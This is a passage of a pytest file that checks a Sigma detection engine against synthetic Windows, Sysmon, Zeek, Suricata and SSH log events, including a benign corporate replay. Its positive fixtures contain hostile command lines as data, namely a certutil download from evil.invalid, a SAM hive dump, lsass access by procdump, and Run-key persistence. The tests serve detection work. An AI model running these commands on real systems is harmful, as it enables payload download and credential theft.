                # Negative: ordinary single internal typo 0xc000006a
                ("windows_event_log", _winsec_xml(4625, {"TargetUserName": "alice", "LogonType": "3", "Status": "0xc000006d", "SubStatus": "0xc000006a", "IpAddress": "10.0.5.10", "WorkstationName": "CORP-LT-042"})),
                # Negative: ordinary internal RDP LogonType 10
                ("windows_event_log", _winsec_xml(4624, {"TargetUserName": "alice", "LogonType": "10", "IpAddress": "10.0.5.10"})),
                # Negative: ordinary 4648 from winlogon.exe / machine `$`
                ("windows_event_log", _winsec_xml(4648, {"SubjectUserName": "WKST01$", "TargetUserName": "svc_app", "ProcessName": r"C:\Windows\System32\cmd.exe"})),
                ("windows_event_log", _winsec_xml(4648, {"SubjectUserName": "alice", "TargetUserName": "alice", "ProcessName": r"C:\Windows\System32\winlogon.exe"})),
                # Missing optional fields
                ("windows_event_log", _winsec_xml(4625, {"TargetUserName": "alice", "IpAddress": "-"})),
            ],
        ),
        (
            "6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5009",
            [
                # Positive 1 (Linux auth): sshd external failed password for invalid user
                ("auth", _auth_syslog("Failed password for invalid user deploybot from 198.51.100.77 port 50110 ssh2")),
                # Positive 2 (Linux auth): sshd external failed PAM auth for root
                ("auth", _auth_syslog("Failed keyboard-interactive/pam for root from 203.0.113.77 port 50111 ssh2")),
                # Positive 3 (Linux auth): sshd external successful root login
                ("auth", _auth_syslog("Accepted publickey for root from 198.51.100.55 port 52012 ssh2")),
                # Positive 4 (Windows Security): external 4624 network logon for Administrator (cross-source!)
                ("windows_event_log", _winsec_xml(4624, {"TargetUserName": "Administrator", "LogonType": "3", "IpAddress": "203.0.113.55"})),
                # Positive 5 (Windows Security): external 4625 failure against krbtgt (cross-source!)
                ("windows_event_log", _winsec_xml(4625, {"TargetUserName": "krbtgt", "LogonType": "3", "IpAddress": "203.0.113.55"})),
            ],
            [
                # Negative: internal user password typo
                ("auth", _auth_syslog("Failed password for alice from 10.0.2.30 port 51200 ssh2")),
                # Boundary: external failed password for non-privileged existing user alice without invalid_user
                ("auth", _auth_syslog("Failed password for alice from 198.51.100.77 port 51201 ssh2")),
                # Negative: internal root SSH publickey logon
                ("auth", _auth_syslog("Accepted publickey for root from 10.0.2.30 port 52013 ssh2")),
                # Negative: external SSH logon for non-privileged user alice
                ("auth", _auth_syslog("Accepted publickey for alice from 198.51.100.55 port 52014 ssh2")),
                # Negative: local interactive sudo without source_ip
                ("auth", _auth_syslog("alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/id", prog="sudo")),
                # Boundary: Windows internal Administrator failure
                ("windows_event_log", _winsec_xml(4625, {"TargetUserName": "Administrator", "LogonType": "3", "IpAddress": "10.0.2.30"})),
            ],
        ),
    ]


@pytest.mark.parametrize(
    "rule_id,positives,negatives",
    _build_batch3_calibration_matrix(),
    ids=[case[0][-4:] for case in _build_batch3_calibration_matrix()],
)
def test_day41_batch3_positive_negative_boundary_missing_null_and_variants(
    rule_id: str,
    positives: List[Tuple[str, str]],
    negatives: List[Tuple[str, str]],
) -> None:
    engine, report = SigmaDetectionEngine.from_directory()
    assert report.issues == () and len(engine.rules) == 40

    expected_tech, expected_sev, _, _, _, _, _ = _DAY41_BATCH3_META[rule_id]

    for src, payload in positives:
        ev = _normalize(src, payload)
        out = engine.evaluate_event_outcome(ev)
        assert out.eligible is True
        assert out.rule_errors == []
        matched = [r for r in out.results if r.detector_id == rule_id]
        assert len(matched) == 1, f"Expected {rule_id} to match {src}: {payload}"
        res = matched[0]
        assert res.severity == expected_sev
        assert expected_tech in res.mitre_techniques
        assert res.confidence == 1.0
        assert set(res.feature_snapshot.keys()) == {
            "categorical",
            "network",
            "process",
            "file",
            "dns",
            "temporal",
        }
        assert "behavioral" not in res.feature_snapshot
        assert "time_since_last_event_from_host" not in res.feature_snapshot["temporal"]

    for src, payload in negatives:
        ev = _normalize(src, payload, allow_warnings=True)
        out = engine.evaluate_event_outcome(ev)
        assert out.eligible is True
        assert out.rule_errors == []
        assert not any(
            r.detector_id == rule_id for r in out.results
        ), f"Unexpected match for {rule_id} on {src}: {payload}"


def test_day41_full_40_rule_positive_coverage_and_cross_source_isolation() -> None:
    engine, report = SigmaDetectionEngine.from_directory()
    assert report.issues == () and len(engine.rules) == 40

    # Build >= 1 positive normalized event targeting every single rule in the 40-rule catalog
    positive_probes: List[Tuple[str, Dict[str, Any]]] = [
        # Baseline Day 36 rules (1001..1005)
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1001", _normalize("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell.exe -EncodedCommand SQBFAFgAKABOAGUAdwA="))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1002", _normalize("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\certutil.exe", "certutil.exe -urlcache -split -f http://evil.invalid/a.exe"))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1003", _normalize("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\cmd.exe", "cmd.exe /c whoami", parent_image=r"C:\Program Files\Microsoft Office\WINWORD.EXE"))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1004", _normalize("zeek", _zeek_json("dns", {"uid": "P1004", "query": "a9f8c7b6d5e4f3a291827364.sub1.tunnel.example", "qtype_name": "A"}))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1005", _normalize("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\reg.exe", r"reg.exe save hklm\sam C:\Temp\sam.hiv"))),
        # Baseline Day 37 rules (2001..2004)
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2001", _normalize("sysmon", _sysmon_xml(10, {"SourceImage": r"C:\Tools\procdump.exe", "TargetImage": r"C:\Windows\System32\lsass.exe", "GrantedAccess": "0x1410"}))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2002", _normalize("sysmon", _sysmon_xml(13, {"EventType": "SetValue", "TargetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Persist", "Details": "powershell.exe -WindowStyle Hidden"}))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2003", _normalize("zeek", _zeek_json("http", {"uid": "P2003", "method": "GET", "host": "evil.invalid", "uri": "/payload.ps1", "user_agent": "Mozilla/5.0"}))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2004", _normalize("auth", _auth_syslog("alice : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -i", prog="sudo"))),
        # Day 39 Batch 1 rules (3001..3012)
        *(
            (rule_id, _normalize("sysmon", _sysmon_process_create_xml(pos[0][0], pos[0][1])))
            for rule_id, _, pos, _ in (*_T1059_CASES, *_T1218_CASES)
        ),
        # Day 40 Batch 2 rules (4001..4010)
        *(
            (rule_id, _normalize("sysmon", _sysmon_xml(pos[0][0], pos[0][1])))
            for rule_id, _, pos, _ in _DAY40_CALIBRATION_CASES
        ),
        # Day 41 Batch 3 rules (5001..5009)
        *(
            (rule_id, _normalize(pos[0][0], pos[0][1]))
            for rule_id, pos, _ in _build_batch3_calibration_matrix()
        ),
    ]

    matched_ids: set[str] = set()
    for target_rule_id, ev in positive_probes:
        out = engine.evaluate_event_outcome(ev)
        assert out.eligible is True
        assert out.rules_executed == 40
        assert out.rule_errors == []
        hits = {r.detector_id for r in out.results}
        assert target_rule_id in hits, f"Expected {target_rule_id} in positive probe results"
        matched_ids.update(hits)

    assert matched_ids == set(report.rule_ids)
    assert len(matched_ids) == 40


def test_day41_multi_source_benign_corporate_replay_zero_false_positives() -> None:
    """
    Synthetic Multi-Source Corporate Benign Replay Evaluation across ALL 40 rules.
    Represents ordinary enterprise activity without classifying benign operations as suspicious.
    """
    engine, report = SigmaDetectionEngine.from_directory()
    assert report.issues == () and len(engine.rules) == 40

    corporate_corpus: List[Tuple[str, str, Dict[str, Any]]] = [
        # 1-5: Sysmon normal workstation & admin activity
        ("sysmon_word", "sysmon", _normalize("sysmon", _sysmon_process_create_xml(r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", r'"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE" /n "C:\Users\alice\Documents\Q4.docx"', parent_image=r"C:\Windows\explorer.exe"))),
        ("sysmon_ps_getsvc", "sysmon", _normalize("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell.exe -NoProfile -Command Get-Service wuauserv", parent_image=r"C:\Windows\System32\WindowsTerminal.exe"))),
        ("sysmon_https_out", "sysmon", _normalize("sysmon", _sysmon_xml(3, {"Image": r"C:\Program Files\Google\Chrome\Application\chrome.exe", "SourceIp": "10.10.1.25", "SourcePort": "54010", "DestinationIp": "198.51.100.12", "DestinationPort": "443", "Protocol": "tcp"}))),
        ("sysmon_procmon", "sysmon", _normalize("sysmon", _sysmon_xml(10, {"SourceImage": r"C:\Windows\System32\svchost.exe", "TargetImage": r"C:\Windows\System32\lsass.exe", "GrantedAccess": "0x1000"}))),
        ("sysmon_onedrive_run", "sysmon", _normalize("sysmon", _sysmon_xml(13, {"EventType": "SetValue", "Image": r"C:\Program Files\Microsoft OneDrive\OneDriveSetup.exe", "TargetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\OneDrive", "Details": r'"C:\Program Files\Microsoft OneDrive\OneDrive.exe" /background'}))),
        # 6-14: Zeek normal network, DNS, HTTP, TLS, file transfers, & operational notice
        ("zeek_conn_https", "zeek", _normalize("zeek", _zeek_json("conn", {"uid": "CORPZC1", "id.orig_h": "10.10.1.25", "id.orig_p": 54011, "id.resp_h": "198.51.100.12", "id.resp_p": 443, "proto": "tcp", "conn_state": "SF"}))),
        ("zeek_conn_smb_int", "zeek", _normalize("zeek", _zeek_json("conn", {"uid": "CORPZC2", "id.orig_h": "10.10.1.25", "id.orig_p": 54012, "id.resp_h": "10.10.0.15", "id.resp_p": 445, "proto": "tcp", "conn_state": "SF"}))),
        ("zeek_dns_m365", "zeek", _normalize("zeek", _zeek_json("dns", {"uid": "CORPZD1", "id.orig_h": "10.10.1.25", "id.resp_h": "10.10.0.2", "id.resp_p": 53, "proto": "udp", "query": "outlook.office365.com", "qtype_name": "A", "rcode_name": "NOERROR"}))),
        ("zeek_dns_dmarc", "zeek", _normalize("zeek", _zeek_json("dns", {"uid": "CORPZD2", "id.orig_h": "10.10.0.25", "id.resp_h": "8.8.8.8", "id.resp_p": 53, "proto": "udp", "query": "_dmarc.mail.corp.example", "qtype_name": "TXT", "rcode_name": "NOERROR"}))),
        ("zeek_dns_ptr", "zeek", _normalize("zeek", _zeek_json("dns", {"uid": "CORPZD3", "id.orig_h": "10.10.1.25", "id.resp_h": "10.10.0.2", "id.resp_p": 53, "proto": "udp", "query": "100.1.10.10.in-addr.arpa", "qtype_name": "PTR", "rcode_name": "NOERROR"}))),
        ("zeek_dns_typo_nx", "zeek", _normalize("zeek", _zeek_json("dns", {"uid": "CORPZD4", "id.orig_h": "10.10.1.25", "id.resp_h": "10.10.0.2", "id.resp_p": 53, "proto": "udp", "query": "missing-finance-report.com", "qtype_name": "A", "rcode_name": "NXDOMAIN"}))),
        ("zeek_http_intranet", "zeek", _normalize("zeek", _zeek_json("http", {"uid": "CORPZH1", "id.orig_h": "10.10.1.25", "id.resp_h": "10.10.0.30", "id.resp_p": 443, "method": "GET", "host": "intranet.corp.example", "uri": "/api/v1/announcements", "user_agent": "Mozilla/5.0", "status_code": 200}))),
        ("zeek_ssl_tls13", "zeek", _normalize("zeek", _zeek_json("ssl", {"uid": "CORPZS1", "id.orig_h": "10.10.1.25", "id.resp_h": "198.51.100.12", "id.resp_p": 443, "version": "TLSv13", "cipher": "TLS_AES_128_GCM_SHA256", "server_name": "login.microsoftonline.com", "resumed": True, "established": True, "validation_status": "ok"}))),
        ("zeek_ssl_internal_ca", "zeek", _normalize("zeek", _zeek_json("ssl", {"uid": "CORPZS2", "id.orig_h": "10.10.1.25", "id.resp_h": "10.10.0.40", "id.resp_p": 8443, "version": "TLSv12", "cipher": "TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256", "established": True, "validation_status": "self signed certificate"}))),
        ("zeek_files_pdf", "zeek", _normalize("zeek", _zeek_json("files", {"fuid": "CORPZF1", "source": "HTTP", "mime_type": "application/pdf", "filename": "Q4-Security-Brief.pdf", "total_bytes": 184320}))),
        ("zeek_files_msi", "zeek", _normalize("zeek", _zeek_json("files", {"fuid": "CORPZF2", "source": "HTTP", "mime_type": "application/x-msi", "filename": "agent-upgrade.msi", "total_bytes": 5242880}))),
        ("zeek_notice_ops", "zeek", _normalize("zeek", _zeek_json("notice", {"uid": "CORPZN1", "note": "CaptureLoss::Too_Much_Loss", "severity": "notice", "msg": "Capture rate dropped 0.1%"}))),
        ("zeek_weird_norm", "zeek", _normalize("zeek", _zeek_json("weird", {"uid": "CORPZW1", "name": "above_hole_data_without_any_acks", "notice": False}))),
        # 19-23: Suricata normal network flow, DNS, HTTP, TLS, & ET INFO telemetry
        ("suricata_flow", "suricata", _normalize("suricata", _suricata_json({"event_type": "flow", "flow_id": 9901, "src_ip": "10.10.1.25", "src_port": 54100, "dest_ip": "198.51.100.12", "dest_port": 443, "proto": "TCP"}))),
        ("suricata_dns", "suricata", _normalize("suricata", _suricata_json({"event_type": "dns", "flow_id": 9902, "src_ip": "10.10.1.25", "dest_ip": "10.10.0.2", "dest_port": 53, "proto": "UDP", "dns": {"rrname": "api.github.com", "rrtype": "A"}}))),
        ("suricata_http", "suricata", _normalize("suricata", _suricata_json({"event_type": "http", "flow_id": 9903, "src_ip": "10.10.1.25", "dest_ip": "10.10.0.30", "dest_port": 80, "proto": "TCP", "http": {"hostname": "intranet.corp.example", "url": "/health", "http_method": "GET", "status": 200}}))),
        ("suricata_tls", "suricata", _normalize("suricata", _suricata_json({"event_type": "tls", "flow_id": 9904, "src_ip": "10.10.1.25", "dest_ip": "198.51.100.12", "dest_port": 443, "proto": "TCP", "tls": {"sni": "docs.python.org"}}))),
        ("suricata_info_alert", "suricata", _normalize("suricata", _suricata_json({"event_type": "alert", "flow_id": 9905, "src_ip": "10.10.1.25", "dest_ip": "198.51.100.12", "dest_port": 443, "proto": "TCP", "alert": {"severity": 3, "action": "allowed", "signature_id": 2000010, "signature": "ET INFO Observed External TLS Traffic", "category": "Not Suspicious Traffic"}}))),
        # 24-28: Windows Security XML normal logins & single expected failed password
        ("win_4624_interactive", "windows_event_log", _normalize("windows_event_log", _winsec_xml(4624, {"TargetUserName": "alice", "TargetDomainName": "CORP", "LogonType": "2", "IpAddress": "127.0.0.1"}, computer="CORP-LT-042"))),
        ("win_4624_smb_int", "windows_event_log", _normalize("windows_event_log", _winsec_xml(4624, {"TargetUserName": "alice", "TargetDomainName": "CORP", "LogonType": "3", "IpAddress": "10.10.1.25"}, computer="FS01.corp.local"))),
        ("win_4624_rdp_int", "windows_event_log", _normalize("windows_event_log", _winsec_xml(4624, {"TargetUserName": "bob", "TargetDomainName": "CORP", "LogonType": "10", "IpAddress": "10.10.1.50"}, computer="JUMP01.corp.local"))),
        ("win_4625_single_typo", "windows_event_log", _normalize("windows_event_log", _winsec_xml(4625, {"TargetUserName": "alice", "LogonType": "3", "Status": "0xc000006d", "SubStatus": "0xc000006a", "IpAddress": "10.10.1.25", "WorkstationName": "CORP-LT-042"}))),
        ("win_4648_winlogon", "windows_event_log", _normalize("windows_event_log", _winsec_xml(4648, {"SubjectUserName": "WKST042$", "TargetUserName": "svc_patch", "TargetServerName": "wsus.corp.local", "ProcessName": r"C:\Windows\System32\winlogon.exe", "IpAddress": "10.10.1.25"}))),
        # 29-32: Linux Auth ordinary SSH keys, expected user typo, disconnect, & routine sudo
        ("lin_sshd_ok", "auth", _normalize("auth", _auth_syslog("Accepted publickey for alice from 10.10.1.25 port 55200 ssh2"))),
        ("lin_sshd_typo", "auth", _normalize("auth", _auth_syslog("Failed password for alice from 10.10.1.25 port 55201 ssh2"))),
        ("lin_sshd_logoff", "auth", _normalize("auth", _auth_syslog("Disconnected from user alice 10.10.1.25 port 55200"))),
        ("lin_sudo_systemctl", "auth", _normalize("auth", _auth_syslog("alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/systemctl status nginx", prog="sudo"))),
    ]

    unexpected_hits: List[Tuple[str, str]] = []
    for label, _, ev in corporate_corpus:
        snapshot = json.loads(json.dumps(ev))
        out = engine.evaluate_event_outcome(ev)
        assert ev == snapshot
        assert out.eligible is True
        assert out.rules_executed == 40
        assert out.rule_errors == []
        for res in out.results:
            unexpected_hits.append((label, res.detector_id))

    assert unexpected_hits == [], f"Unexpected corporate replay false positives: {unexpected_hits}"


def test_day41_missing_dependencies_and_scope_boundaries() -> None:
    # 1. Explicit missing logsource.service values fail strictly at load time
    for svc, prod in (("notice", "zeek"), ("su", "linux")):
        bad_yaml = (
            f"title: Unsupported {prod} {svc}\n"
            f"logsource:\n  product: {prod}\n  service: {svc}\n"
            "detection:\n  sel:\n    action: 'test'\n  condition: sel\n"
        )
        with pytest.raises(SigmaUnsupportedRuleError):
            parse_sigma_rule_yaml(bad_yaml)

    # 2. Unmapped metadata.source_fields remain preserved by normalizer without silent field-map edits
    conn_norm = _normalize(
        "zeek",
        _zeek_json(
            "conn",
            {
                "uid": "ZCONN_MAP_GAP",
                "id.orig_h": "10.0.1.10",
                "id.resp_h": "198.51.100.10",
                "id.resp_p": 443,
                "proto": "tcp",
                "conn_state": "SF",
                "orig_bytes": 1200,
                "resp_bytes": 4800,
                "duration": 1.25,
            },
        ),
    )
    assert conn_norm["metadata"]["source_fields"]["conn_state"] == "SF"
    assert conn_norm["metadata"]["source_fields"]["orig_bytes"] == 1200
    for unmapped_conn in ("conn_state", "history", "orig_bytes", "resp_bytes", "duration"):
        assert unmapped_conn not in AUTOSOC_SIGMA_FIELD_MAP

    notice_norm = _normalize(
        "zeek",
        _zeek_json(
            "notice",
            {"uid": "ZNOT_MAP_GAP", "note": "Scan::Port_Scan", "msg": "scan detected", "sub": "20 ports"},
        ),
    )
    assert notice_norm["event_type"] == "alert.ids"
    assert notice_norm["metadata"]["source_fields"]["note"] == "Scan::Port_Scan"
    for unmapped_notice in ("note", "msg", "sub", "actions"):
        assert unmapped_notice not in AUTOSOC_SIGMA_FIELD_MAP

    # 3. Unmapped Sysmon EID 8 fields and unsupported correlation/behavioral rules remain rejected
    for unmapped_s8 in ("StartAddress", "StartModule", "StartFunction"):
        assert unmapped_s8 not in AUTOSOC_SIGMA_FIELD_MAP

    corr_yaml = (
        "title: Out of Scope Correlation Brute Force\n"
        "logsource:\n  product: windows\n  service: security\n"
        "detection:\n  sel:\n    EventID: 4625\n  condition: sel | count() by IpAddress > 5\n"
    )
    with pytest.raises(SigmaUnsupportedRuleError):
        parse_sigma_rule_yaml(corr_yaml)


def test_day41_sync_async_parity_persistence_redaction_and_runtime_disabled() -> None:
    engine, report = SigmaDetectionEngine.from_directory()
    assert report.issues == () and len(engine.rules) == 40
    pipeline_svc = DetectionResultPipelineService(
        feature_extractor=_EXTRACTOR,
        detector=engine,
    )

    samples = [
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5001", _normalize("zeek", _zeek_json("dns", {"uid": "P5001", "query": "84f1c9a2e4b8d103.c2.tunnel", "qtype_name": "NULL"}))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5004", _normalize("zeek", _zeek_json("conn", {"uid": "P5004", "id.orig_h": "198.51.100.66", "id.resp_h": "10.0.2.15", "id.resp_p": 3389, "proto": "tcp"}))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5007", _normalize("suricata", _suricata_json({"event_type": "alert", "flow_id": 500799, "src_ip": "10.0.4.20", "dest_ip": "198.51.100.77", "alert": {"severity": 1, "action": "allowed", "signature": "ET MALWARE Beacon --token=SuricataSecret41", "category": "A Network Trojan was Detected"}}))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5008", _normalize("windows_event_log", _winsec_xml(4625, {"TargetUserName": "alice", "LogonType": "3", "Status": "0xc0000234", "SubStatus": "0xc0000234", "IpAddress": "10.0.5.10"}))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d5009", _normalize("auth", _auth_syslog("Failed password for invalid user admin from 198.51.100.77 port 50112 ssh2"))),
    ]

    async def _run() -> None:
        sess = InMemoryDetectionResultsSession()
        for idx, (rule_id, ev) in enumerate(samples):
            feats = _EXTRACTOR.extract_features(ev)
            sync_out = engine.evaluate_event_outcome(ev, features=feats)
            async_out = await engine.evaluate_event_outcome_async(ev, features=feats)
            proto_list = await engine.evaluate(ev, feats)

            s_hit = next(r for r in sync_out.results if r.detector_id == rule_id)
            a_hit = next(r for r in async_out.results if r.detector_id == rule_id)
            p_hit = next(r for r in proto_list if r["detector_id"] == rule_id)

            assert s_hit.rule_metadata == a_hit.rule_metadata == p_hit["rule_metadata"]
            assert s_hit.explanation_data == a_hit.explanation_data == p_hit["explanation_data"]
            assert s_hit.evidence == a_hit.evidence
            assert s_hit.severity == a_hit.severity == p_hit["severity"]
            assert s_hit.mitre_techniques == a_hit.mitre_techniques
            assert s_hit.feature_snapshot == a_hit.feature_snapshot

            norm_row = NormalizedEvent(
                id=400 + idx,
                raw_envelope_id=400 + idx,
                event_id=ev["event_id"],
                ingestion_id=ev["ingestion_id"],
                event_timestamp=ev["timestamp"],
                source_type=ev["source"],
                sensor_id="sensor-day41-01",
                event_category=ev["event_category"],
                event_type=ev["event_type"],
                host=ev["host"],
                user_name=ev["user"],
                source_ip=ev["source_ip"],
                destination_ip=ev["destination_ip"],
                source_port=ev["source_port"],
                destination_port=ev["destination_port"],
                protocol=ev["protocol"],
                process=ev["process"],
                file_hash=ev["file_hash"],
                domain=ev["domain"],
                command_line=ev["command_line"],
                severity=ev["severity"],
                event_metadata=ev["metadata"],
                normalization_status="normalized",
            )
            persist_summary = await pipeline_svc.process_normalized_event(sess, norm_row)
            assert persist_summary["status"] == "persisted"
            rec = next(
                r
                for r in sess.detection_result_rows
                if r.source_event_id == ev["event_id"] and r.detector_id == rule_id
            )
            validate_detection_result_record_payloads(rec)
            api_obj = serialize_detection_result_for_api(rec)
            assert "SuricataSecret41" not in json.dumps(api_obj.model_dump())
            dto = to_detection_result_dto(rec)
            cand = sigma_result_to_detection_candidate(dto, norm_row)
            assert cand.rule_id == rule_id

    asyncio.run(_run())

    # Runtime stays strictly disabled by default
    default_settings = Settings(_env_file=None)
    assert default_settings.SIGMA_DETECTION_ENABLED is False
    assert resolve_runtime_detection_hook(default_settings) is None
    assert inspect.signature(IngestionService.ingest_envelope).parameters["detection_hook"].default is None
    assert inspect.signature(KafkaIngestionBridge.__init__).parameters["detection_hook"].default is None
    assert kafka_ingestion_bridge._detection_hook is None
